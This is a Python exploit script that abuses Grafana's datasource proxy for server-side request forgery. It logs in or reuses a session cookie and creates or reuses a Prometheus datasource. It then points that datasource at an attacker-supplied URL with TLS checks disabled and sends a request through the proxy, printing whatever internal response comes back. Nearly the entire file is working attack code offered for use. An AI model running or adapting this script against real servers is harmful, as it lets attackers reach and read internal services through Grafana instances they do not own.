#!/usr/bin/env python3
#Modified by AswXrd on 2025-12-28
# Based on original work by @RandomRobbieBF
#
#This program is free software: you can redistribute it and/or modify
# it under the terms of the GNU General Public License as Published by
# the Free Software Foundation, either version 3 of the License.

import requests
import json
import sys
import argparse
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
session = requests.Session()

# ======================
# Arguments
# ======================
parser = argparse.ArgumentParser()
parser.add_argument("-u", "--url", required=True, help="SSRF target URL")
parser.add_argument("-H", "--host", required=True, help="Grafana host (http://host:3000)")
parser.add_argument("-U", "--username", default="", help="Grafana username")
parser.add_argument("-P", "--password", default="", help="Grafana password")
parser.add_argument("-s", "--session", default="", help="Existing grafana_session")
args = parser.parse_args()

ghost = args.host.rstrip("/")
ssrf_url = args.url
username = args.username
password = args.password
sessionid = args.session

ORG_ID = 1
DS_NAME = "SSRF-TESTING"

# ======================
# Common Headers
# ======================
def headers():
    return {
        "Accept": "application/json",
        "Content-Type": "application/json",
        "x-grafana-org-id": str(ORG_ID),
        "Origin": ghost,
        "Connection": "close"
    }

# ======================
# Login
# ======================
def login():
    global sessionid
    body = json.dumps({
        "user": username,
        "password": password,
        "email": ""
    })

    r = session.post(
        f"{ghost}/login",
        data=body,
        headers=headers(),
        cookies={"redirect_to": "%2F"},
        verify=False
    )

    if "grafana_session" in r.cookies:
        sessionid = r.cookies["grafana_session"]
    elif "grafana_sess" in r.cookies:
        sessionid = r.cookies["grafana_sess"]
    else:
        print("[-] Login failed")
        sys.exit(1)

# ======================
# Get Existing DS ID
# ======================
def get_existing_id():
    r = session.get(
        f"{ghost}/api/datasources/name/{DS_NAME}",
        headers=headers(),
        cookies={"grafana_session": sessionid},
        verify=False
    )

    if r.status_code == 200:
        return str(r.json()["id"])

    r = session.get(
        f"{ghost}/api/datasources",
        headers=headers(),
        cookies={"grafana_session": sessionid},
        verify=False
    )

    if r.status_code == 200:
        for ds in r.json():
            if ds.get("name") == DS_NAME:
                return str(ds["id"])

    print("[-] Existing datasource not found")
    sys.exit(1)

# ======================
# Create or Reuse DS
# ======================
def create_or_get_id():
    payload = json.dumps({
        "name": DS_NAME,
        "type": "prometheus",
        "access": "proxy",
        "isDefault": False
    })

    r = session.post(
        f"{ghost}/api/datasources",
        data=payload,
        headers=headers(),
        cookies={"grafana_session": sessionid},
        verify=False
    )

    if r.status_code == 200:
        return str(r.json()["id"])

    if r.status_code == 409:
        return get_existing_id()

    print("[-] Failed to create datasource")
    print(r.text)
    sys.exit(1)

# ======================
# Get Current Version
# ======================
def get_version(ds_id):
    r = session.get(
        f"{ghost}/api/datasources/{ds_id}",
        headers=headers(),
        cookies={"grafana_session": sessionid},
        verify=False
    )

    if r.status_code == 200:
        return r.json()["version"]

    print("[-] Failed to fetch datasource version")
    sys.exit(1)

# ======================
# Update DS for SSRF
# ======================
def update_ssrf(ds_id):
    version = get_version(ds_id)

    payload = json.dumps({
        "id": int(ds_id),
        "orgId": ORG_ID,
        "name": DS_NAME,
        "type": "prometheus",
        "access": "proxy",
        "url": ssrf_url,
        "basicAuth": False,
        "isDefault": False,
        "jsonData": {
            "tlsSkipVerify": True,
            "httpMethod": "GET"
        },
        "version": version,
        "readOnly": False
    })

    r = session.put(
        f"{ghost}/api/datasources/{ds_id}",
        data=payload,
        headers=headers(),
        cookies={"grafana_session": sessionid},
        verify=False
    )

    if r.status_code != 200:
        print("[-] Update failed")
        print(r.text)
        sys.exit(1)

# ======================
# Trigger SSRF
# ======================
def trigger(ds_id):
    r = session.get(
        f"{ghost}/api/datasources/proxy/{ds_id}/",
        headers=headers(),
        cookies={"grafana_session": sessionid},
        verify=False
    )

    print(f"[+] SSRF status: {r.status_code}")
    print(r.text)

# ======================
# Main
# ======================
if username:
    login()

if not sessionid:
    print("[-] No session available")
    sys.exit(1)

ds_id = create_or_get_id()
update_ssrf(ds_id)
trigger(ds_id)

